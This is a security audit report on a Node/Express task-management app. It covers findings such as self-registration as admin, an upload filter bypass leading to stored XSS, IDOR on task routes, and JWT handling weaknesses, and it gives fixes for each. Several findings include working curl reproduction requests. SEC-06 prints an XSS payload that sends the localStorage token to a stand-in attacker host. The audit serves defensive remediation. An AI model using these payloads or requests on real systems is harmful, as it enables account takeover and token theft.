# TaskFlow Pro — Security Audit

> Phase 0 deliverable. **Static analysis only.** No exploit was executed against a
> running instance, because the server cannot boot (see `EXISTING_SYSTEM_AUDIT.md`
> §7). Every finding is traceable to a file and line and is reproducible once the
> app is running.
>
> Severity uses CVSS-style reasoning: **Critical** = full compromise from an
> unauthenticated or low-privilege position; **High** = privilege or data boundary
> crossed; **Medium** = defence weakened, needs a second condition;
> **Low** = hardening gap.

## 0. Scorecard

| Severity | Count | IDs |
|---|---|---|
| Critical | 4 | SEC-01 … SEC-04 |
| High | 6 | SEC-05 … SEC-10 |
| Medium | 8 | SEC-11 … SEC-18 |
| Low | 5 | SEC-19 … SEC-23 |

| Control | Status |
|---|---|
| Authentication | present, working |
| Authorization (role) | present, coarse |
| Authorization (resource-level) | **absent on 4 endpoints** |
| Password hashing | bcrypt cost 10 ✅ |
| SQL injection | **not found** — all queries parameterised ✅ |
| XSS | **systemic** — no output encoding anywhere |
| CSRF | not applicable (Bearer token, not cookies) |
| Rate limiting | **absent** |
| Security headers | **absent** |
| File upload validation | **broken** (extension bypass) |
| Secret management | **absent** (no `.env.example`, no `.gitignore`) |
| Audit logging | partial, destructible |

---

## SEC-01 · CRITICAL — Unauthenticated privilege escalation via self-registration

**Files:** `frontend/pages/register.html:18-25`, `backend/controllers/auth.controller.js:6-23`

```html
<!-- register.html:18-25 -->
<select id="role">
  <option value="viewer">Viewer</option>
  <option value="task_manager">Task Manager</option>
  <option value="admin">Admin</option>
</select>
```

```js
// auth.controller.js:13
const safeRole = ['admin', 'task_manager', 'viewer'].includes(role) ? role : 'viewer';
```

The variable is named `safeRole` but the allow-list **includes `admin`**. The
value comes straight from the request body. The public HTML form exposes it.

**Impact:** any anonymous visitor becomes a platform administrator in one
request. Admin grants `DELETE /api/users/:id` (cascading task deletion),
`PUT /api/users/:id` (role assignment), `DELETE /api/tasks/:id` and the full user
directory. Complete takeover.

**Reproduction**

```bash
curl -X POST http://localhost:5000/api/auth/register \
  -H 'Content-Type: application/json' \
  -d '{"name":"x","email":"x@x.com","password":"123456","role":"admin"}'
# 201 { "token": "...", "user": { "role": "admin" } }
```

**Fix direction:** force `role = 'viewer'` on the public endpoint; delete the role
selector from `register.html`; expose `POST /api/v1/users` (admin-only) for
creating privileged accounts.

---

## SEC-02 · CRITICAL — Stored XSS via file-upload extension bypass (shell upload of HTML)

**Files:** `backend/middleware/upload.middleware.js:12-24`, `backend/server.js:17`

```js
// upload.middleware.js:12-18
const fileFilter = (req, file, cb) => {
  const allowed = /jpeg|jpg|png|gif|pdf|doc|docx|txt|xls|xlsx|mp4|zip/;
  const ext  = allowed.test(path.extname(file.originalname).toLowerCase());
  const mime = allowed.test(file.mimetype);
  if (ext || mime) cb(null, true);      // ← OR, not AND
  else cb(new Error('File type not supported'), false);
};
```

```js
// upload.middleware.js:4-10
const storage = multer.diskStorage({
  destination: (req, file, cb) => cb(null, 'uploads/'),
  filename: (req, file, cb) => {
    const unique = Date.now() + '-' + Math.round(Math.random() * 1e9);
    cb(null, unique + path.extname(file.originalname));   // ← extension preserved
  }
});
```

Two defects compose into a full exploit:

1. The filter is `ext || mime`. Supplying `Content-Type: image/png` on an
   `.html` file satisfies the `mime` branch, so the upload passes.
2. The stored filename keeps the attacker's **`.html` extension**.

`server.js:17` then serves that directory statically:

```js
app.use('/uploads', express.static(path.join(__dirname, '../uploads')));
```

`express.static` infers `Content-Type: text/html` from the `.html` suffix, so the
browser executes it **on the application's own origin**.

**Impact:** persistent JavaScript execution for any user who opens the attachment
link, including administrators — session/token theft from `localStorage`, and
full account takeover. Doubles as an unrestricted file-write primitive: the
publicly served directory accepts `.zip`, `.xls`, `.mp4` and executable-adjacent
binaries up to 10 MB.

**Reproduction**

```bash
# 1. get a token (see SEC-01) then:
curl -X POST http://localhost:5000/api/tasks/1/attachments \
  -H "Authorization: Bearer $TOKEN" \
  -F 'file=@payload.html;type=image/png'
# 201 { "file": { "path": "uploads/1774-123.html", ... } }
# 2. browse http://localhost:5000/uploads/1774-123.html  → JS executes
```

**Fix direction:** allow-list by **extension AND sniffed magic bytes**, never by
client MIME; store under a random opaque name with **no** client extension;
serve uploads with `Content-Disposition: attachment` and
`X-Content-Type-Options: nosniff`; put uploads off-origin or behind auth.

---

## SEC-03 · CRITICAL — IDOR: any authenticated user can move any task on the Kanban board

**Files:** `backend/routes/task.routes.js:13`, `backend/controllers/task.controller.js:222-244`

```js
// task.routes.js:13 — no role gate, no ownership gate
router.patch('/:id/status', verifyToken, ctrl.updateTaskStatus);
```

```js
// task.controller.js:222-244 — no comparison against req.user.id anywhere
const [existing] = await db.query('SELECT * FROM tasks WHERE id = ?', [req.params.id]);
...
await db.query('UPDATE tasks SET status = ?, updated_at = NOW() WHERE id = ?', [status, req.params.id]);
```

Compare with `PUT /api/tasks/:id`, which *does* check ownership
(`task.controller.js:155-156`). The status route was added for drag-and-drop
(`kanban.html:45`) and skipped the check.

**Impact:** a `viewer` — the lowest role, which is explicitly scoped to
`assigned_to = me OR created_by = me` in `getAllTasks`
(`task.controller.js:117`) — can mutate any task in the organisation by id.
Integrity loss, audit-log poisoning (each call writes a `status_changed` row as
the attacker), and false "completed" states.

**Reproduction**

```bash
curl -X PATCH http://localhost:5000/api/tasks/999/status \
  -H "Authorization: Bearer $VIEWER_TOKEN" \
  -H 'Content-Type: application/json' -d '{"status":"done"}'
# 200 { "message": "Status updated" }
```

---

## SEC-04 · CRITICAL — IDOR: cross-tenant read of any task, its comments and its attachments

**Files:** `backend/routes/task.routes.js:10,14,15`, `backend/controllers/task.controller.js:130-146,246-285`

```js
// getTaskById — returns everything, for any id, to any token holder
const [tasks]       = await db.query(`SELECT ... WHERE t.id = ?`, [req.params.id]);
const [attachments] = await db.query('SELECT a.* ... WHERE a.task_id = ?', [req.params.id]);
const [comments]    = await db.query('SELECT c.* ... WHERE c.task_id = ?', [req.params.id]);
const [logs]        = await db.query('SELECT al.* ... WHERE al.task_id = ?', [req.params.id]);
res.json({ ...tasks[0], attachments, comments, activity_logs: logs });
```

The same absence of a check appears in `addComment` (`:246-271`) and
`uploadAttachment` (`:273-285`).

**Impact:** enumerate `/api/tasks/1..N` with a viewer token and read every task
description, every comment, every attachment path (which is then downloadable
**without authentication** — see SEC-14) and the full activity history. The
`assigned_to` scoping in `getAllTasks` gives a false sense of tenant isolation
that the detail endpoint does not enforce.

**Impact class:** data exfiltration; the scoping on the list endpoint is
security theatre.

---

## SEC-05 · HIGH — Role is trusted from the JWT and never re-read from the database

**Files:** `backend/middleware/auth.middleware.js:9-15`, `backend/controllers/auth.controller.js:34`

```js
const decoded = jwt.verify(token, process.env.JWT_SECRET);
req.user = decoded;          // role comes from the token, not the DB
next();
```

`isAdmin` / `isTaskManagerOrAdmin` then read `req.user.role`
(`auth.middleware.js:17-26`).

**Impact:** authorisation decisions use a snapshot from login time.
- Demoting an admin does **not** revoke admin rights until the token expires.
- Deleting or deactivating a user does **not** invalidate their token —
  `login` checks `is_active = 1` (`auth.controller.js:29`), but no middleware
  ever re-checks it. A disabled ex-employee keeps full access.
- There is no `logout` endpoint and no denylist (`api.js:53-57` deletes the token
  from `localStorage` only).

**Fix direction:** load the user by id in the auth middleware, reject if
`is_active = 0`, and take the role from the row, not the token.

---

## SEC-06 · HIGH — Systemic stored XSS: no output encoding anywhere

**Files (13 render sites):** `layout.js:167-170,223,233`; `dashboard.html:52`; `tasks.html:99`; `kanban.html:82-83,86,90`; `task-detail.html:48-49,66,69,99,118`; `teams.html:46-57`; `activity.html:50-53`; `admin-dashboard.html:69-70,95`; `users.html:71-73,88`

Every one interpolates server data into a template literal assigned to
`innerHTML`:

```js
// tasks.html:99
<div class="task-title">${t.title}</div>

// task-detail.html:69
<div class="text">${c.comment_text}</div>

// admin-dashboard.html:69
<td><strong>${u.name}</strong></td>
```

Nothing escapes. A task titled

```html
<img src=x onerror="fetch('https://evil/?t='+localStorage.tf_token)">
```

executes for every user who opens the task list, the Kanban board, the dashboard,
the admin user table or the activity log.

**Impact:** token theft from `localStorage` (SEC-07 turns that into durable
account takeover), UI redress, forced privileged actions. `task-detail.html:48`
renders the **description** as HTML by design, so a plain `description` is also a
sink, not only a `title`.

**Fix direction:** a single `escapeHtml()` helper applied at every interpolation,
or move rendering to `textContent`/DOM construction. For rich text, sanitise with
a strict allow-list (DOMPurify) rather than rendering raw.

---

## SEC-07 · HIGH — JWTs stored in `localStorage`, no revocation, no rotation, no expiry discipline

**Files:** `frontend/assets/js/api.js:6,53-57`; `frontend/assets/js/utils.js:8-37`; `backend/controllers/auth.controller.js:18,34`

```js
const getToken = () => localStorage.getItem('tf_token');
```

```js
const token = jwt.sign({ id, name, email, role }, process.env.JWT_SECRET,
                        { expiresIn: process.env.JWT_EXPIRES_IN });
```

- Any XSS (SEC-02, SEC-06) reads the token directly — `localStorage` is not
  `HttpOnly`.
- `expiresIn` is `process.env.JWT_EXPIRES_IN`. If `.env` is missing (the repo
  ships no `.env.example`), this is `undefined` and `jwt.sign` **throws**, so
  registration and login return `500`. If it is set to a long value, that value
  is the entire revocation window.
- No refresh token, no rotation, no `jti`, no denylist, no `logout` endpoint.
- Payload contains `name` and `email` — PII inside a token that JS can read.

**Fix direction:** move the access token to an `HttpOnly; Secure; SameSite=Lax`
cookie (with CSRF token) or keep the bearer token **and** shorten it to ~15 min
with a rotating refresh token plus server-side revocation.

---

## SEC-08 · HIGH — No rate limiting on authentication or anywhere else

**Files:** `backend/server.js:9-32` — only `cors()`, `express.json()`, `express.urlencoded()` are applied globally. No `express-rate-limit`, no per-IP throttle, no account lockout.

**Impact:** unlimited online password guessing against `POST /api/auth/login`
(`auth.routes.js:7`) and **unlimited account creation** against
`POST /api/auth/register` (`auth.routes.js:6`). Combined with SEC-01 an attacker
can mint admin accounts in a loop. bcrypt cost 10 slows each attempt but does not
prevent volume.

**Fix direction:** `express-rate-limit` on `/auth/*` (e.g. 10 requests / 15 min /
IP + per-email counter) plus a global limiter.

---

## SEC-09 · HIGH — Uploaded files are served with no authentication and no authorization

**Files:** `backend/server.js:17`, `backend/controllers/task.controller.js:278,102`

```js
app.use('/uploads', express.static(path.join(__dirname, '../uploads')));
```

The `file_path` written to the DB is `req.file.path`, i.e. `uploads/<name>`. The
frontend links to it as `/${a.file_path}` (`task-detail.html:102`). Any person who
knows or guesses the filename downloads the file with **no token at all** — the
`/uploads` mount has no `verifyToken`.

Filenames are `Date.now() + '-' + Math.random()*1e9`, so guessing is hard, but the
path is disclosed by `GET /api/tasks/:id` (SEC-04) to any token holder, and once
observed it is permanent and unauthenticated. Deleting the attachment row never
deletes the file (no `unlink` anywhere), so exposure outlives "deletion".

**Fix direction:** serve through an authenticated controller that checks task
access, or use signed, expiring URLs from object storage.

---

## SEC-10 · HIGH — Admin can silently and irreversibly destroy another user's data

**Files:** `backend/controllers/user.controller.js:22-30`, `database/schema.sql:51`

```js
await db.query('DELETE FROM users WHERE id = ?', [req.params.id]);
```

with `FOREIGN KEY (created_by) REFERENCES users(id) ON DELETE CASCADE`
(`schema.sql:51`).

**Impact:** deleting a user hard-deletes every task they created, plus every
comment, attachment row and notification hanging off those tasks, plus their
entire `activity_logs` history (C5/C6 in `DATABASE_AUDIT.md`). The UI warning at
`admin-dashboard.html:130` says only "All their tasks will be affected". There is
no confirmation of scope, no soft delete, no undo, no backup step.

**Fix direction:** soft delete (`is_active = 0` + `deleted_at`), or
`ON DELETE SET NULL` for `created_by`, and reassignment workflow before purge.

---

## SEC-11 · MEDIUM — Deactivated users retain full access (no session invalidation)

Covered structurally by SEC-05, listed separately because it is the operational
consequence: `is_active` is enforced **only** in the login query
(`auth.controller.js:29`). `verifyToken` never consults the database, so
`PUT /api/users/:id` with `is_active: 0` (`admin-dashboard.html:125`) does not
disconnect the user. An admin who "deactivates" a leaver achieves nothing until
the JWT expires.

---

## SEC-12 · MEDIUM — Verbose error messages leak schema and internals

**Files:** `backend/controllers/auth.controller.js:21,37`; `backend/controllers/task.controller.js:103,126,144,205,218,242`

```js
res.status(500).json({ message: 'Server error', error: err.message });
```

Raw MySQL errors reach the client, e.g.
`ER_BAD_FIELD_ERROR: Unknown column 'x' in 'field list'`,
`ER_DUP_ENTRY: Duplicate entry 'a@b.com' for key 'users.email'`,
`ER_DATA_TOO_LONG`. This discloses table/column names, index names and value
constraints, which accelerates SQL-oriented attacks and confirms enumeration
oracles.

**Fix direction:** log `err` server-side with a request id; return
`{ error: { code: 'INTERNAL_ERROR', requestId } }` to the client. Only 4xx
validation errors should describe the problem.

---

## SEC-13 · MEDIUM — Mass assignment on user update

**File:** `backend/controllers/user.controller.js:12-20`

```js
const { name, role, is_active } = req.body;
await db.query('UPDATE users SET name=?, role=?, is_active=? WHERE id=?',
               [name, role, is_active, req.params.id]);
```

All three columns are written unconditionally:

- Omit `name` → `NULL` into a `NOT NULL` column → `ER_BAD_NULL_ERROR` → `500`
  (SEC-12 leaks the constraint).
- `role` is not validated against the enum, so `"superadmin"` produces an
  `ER_DATA_TOO_LONG`/truncation error → `500`.
- `is_active` is not coerced, so `"yes"` is silently stored as `0` in non-strict
  mode — **deactivating the user by accident**.
- No guard prevents an admin from removing the last admin or changing their own
  role, locking the platform out.

**Fix direction:** whitelist with a validator, `PATCH` semantics (only supplied
fields), enum check, and a "last admin" invariant.

---

## SEC-14 · MEDIUM — Passwords have no server-side policy

**Files:** `frontend/pages/register.html:43`, `frontend/pages/profile.html:60`

```js
if (password.length < 6) { ... }        // register.html — client only
if (nw.length < 6) { ... }              // profile.html   — client only
```

`auth.controller.js:9` checks only that the field is non-empty. `changePassword`
(`:51-64`) accepts any `newPassword`, including a 1-character string, and does not
verify that the new password differs from the old. `bcrypt` cost 10 is fine.

---

## SEC-15 · MEDIUM — CORS is fully open

**File:** `backend/server.js:12`

```js
app.use(cors());     // Access-Control-Allow-Origin: *
```

Bearer-token auth limits the blast radius (a cross-origin page cannot read
`localStorage` of this origin), so this is not itself an exploit — but it makes
the API callable from any website, removes a defence-in-depth layer, and becomes
directly exploitable the moment auth moves to cookies (the recommended fix for
SEC-07). Should be a strict allow-list from configuration.

---

## SEC-16 · MEDIUM — No security headers

**File:** `backend/server.js:9-18` — no `helmet`, no CSP, no `X-Frame-Options`, no
`X-Content-Type-Options`, no `Referrer-Policy`, no `Strict-Transport-Security`.

- Missing `X-Frame-Options` → clickjacking of the admin panel
  (`admin-dashboard.html` has destructive buttons behind a single `confirm()`).
- Missing CSP → nothing mitigates SEC-06; a CSP without `'unsafe-inline'` would
  have blocked most of it.
- Missing `nosniff` → contributes to SEC-02.

---

## SEC-17 · MEDIUM — `activity_logs` is not tamper-evident and is destroyed with the actor

`schema.sql:82-87`: `user_id NOT NULL ... ON DELETE CASCADE`, and
`activity_logs.description` is a free-text sentence built by interpolation in
`task.controller.js:87,168,172,215,231,252,280`. An authenticated user controls
part of that text (their own `name`, task titles they set), so the audit trail can
be made to contain injected markup (SEC-06 sink at `activity.html:50-53`) and
disappears entirely when the actor is deleted (SEC-10).

Admin actions on users (`user.controller.js:12-30`) are **not logged at all**.
There is no record of who changed whose role, or who deleted a user.

---

## SEC-18 · MEDIUM — Missing secrets hygiene: no `.env.example`, no `.gitignore`

The archive contains **no** `.gitignore`, **no** `.env`, and **no**
`.env.example`. Five modules call `dotenv.config()` independently
(`server.js:7`, `db.config.js:2`, `email.config.js:2`, `auth.controller.js:4`,
`auth.middleware.js:2`), which means:

- Nothing documents the required variables, so operators invent them — and the
  two that break auth (`JWT_SECRET`, `JWT_EXPIRES_IN`) fail late and confusingly.
- With no `.gitignore`, the first `.env` created will be committed, taking
  `DB_PASSWORD`, `JWT_SECRET` and `EMAIL_PASS` with it.
- There is no secret-strength check: `JWT_SECRET` is used as-is, even if empty,
  which makes tokens forgeable.

---

## SEC-19 · LOW — Demo credentials published in the login UI

`frontend/index.html:28-30` renders
`Demo: admin@taskflow.com / password`. Harmless in a classroom demo, unacceptable
in anything reachable from a network.

---

## SEC-20 · LOW — JWT verification does not pin the algorithm

**File:** `backend/middleware/auth.middleware.js:9`

```js
const decoded = jwt.verify(token, process.env.JWT_SECRET);
```

With `jsonwebtoken` v9 + an HMAC secret this is not exploitable in practice
(`alg: none` and RS/HS confusion are rejected), so this is defence-in-depth, not a
vulnerability. Pinning `{ algorithms: ['HS256'] }` makes the guarantee explicit and
survives a future secret-type change or downgrade.

---

## SEC-21 · LOW — A real file is committed to the repository

`uploads/1774323332640-995963953.pdf` — 2,579,414 bytes — is checked in. It is
served publicly at `/uploads/...` (SEC-09). Whether it is a personal document is
unknown, but committing user uploads is both a privacy and a repo-size problem.

---

## SEC-22 · LOW — API 404s are masked by the SPA fallback

**File:** `backend/server.js:30-32`. `GET /api/anything` returns
`200 text/html` with the login page. Automated scanners and clients cannot
distinguish "not found" from "exists", and the frontend's
`res.json()` throws, surfacing a misleading "Request failed" (`api.js:19-20`).

---

## SEC-23 · LOW — No request correlation, no structured logging, no audit of auth events

`console.log` / `console.error` only (`server.js:56,58,64`; `db.config.js:17-18`;
`email.config.js:20,22`; `task.controller.js:70,73`). No login success/failure
record, no IP capture, no request id. Failed logins cannot be investigated, and
SEC-12's `err.message` cannot be correlated to a server-side stack trace.

---

## 6. What is already correct

Worth stating explicitly, because the redesign must not regress these:

| Control | Evidence |
|---|---|
| **Parameterised SQL everywhere** | 60+ `db.query(sql, params)` calls; the only interpolated fragments are `?`-placeholders appended conditionally (`task.controller.js:117-121,290-292`). No string concatenation of user input into SQL was found. **No SQL injection.** |
| `LIKE` wildcards are parameterised | `task.controller.js:121` — `%${search}%` is a bound parameter, so wildcard injection is limited to pattern semantics, not SQL |
| Passwords are bcrypt-hashed, cost 10 | `auth.controller.js:12,58` |
| Login uses a single generic message for both "no such user" and "wrong password" | `auth.controller.js:30,33` — no user enumeration via login |
| Login screens the `is_active` flag | `auth.controller.js:29` |
| Login query does not return `password_hash` to the client | `auth.controller.js:35` builds the response object explicitly |
| `getAllUsers` projection excludes `password_hash` | `user.controller.js:5` |
| List endpoints scope `viewer` to their own rows | `task.controller.js:117`, `:291` |
| Role gates exist on the destructive routes | `isAdmin` on `DELETE /tasks/:id`, `DELETE /users/:id`, `DELETE /teams/:id/members/:userId` |
| Self-deletion is blocked | `user.controller.js:24` |
| Upload size capped at 10 MB | `upload.middleware.js:23` |
| `.env` values are read from the environment, never hard-coded in source | `db.config.js:5-8`, `auth.middleware.js:9` |

## 7. Remediation order

1. **SEC-01** — remove the role selector from public registration. One-line fix, closes total takeover.
2. **SEC-02 / SEC-09** — rewrite the upload filter (extension **and** magic bytes), opaque filenames, `Content-Disposition: attachment`, authenticated download route.
3. **SEC-03 / SEC-04** — a shared `requireTaskAccess(req)` resource-level guard on every `/:id` task route.
4. **SEC-05 / SEC-07** — re-load the user in `verifyToken`, check `is_active`, shorten token life, add refresh + revocation.
5. **SEC-06** — `escapeHtml()` at every interpolation, plus a CSP that forbids inline script.
6. **SEC-08 / SEC-16** — `express-rate-limit` and `helmet` in the global middleware stack.
7. **SEC-10 / SEC-17 / SEC-13** — soft delete, durable audit log, validated `PATCH /users/:id`.
8. **SEC-11 / SEC-12 / SEC-14 / SEC-15 / SEC-18** — hardening.

Items 1-6 are addressed by the Phase 1 redesigned backend in `backend/`; the
remaining frontend sinks (SEC-06) require a frontend phase.
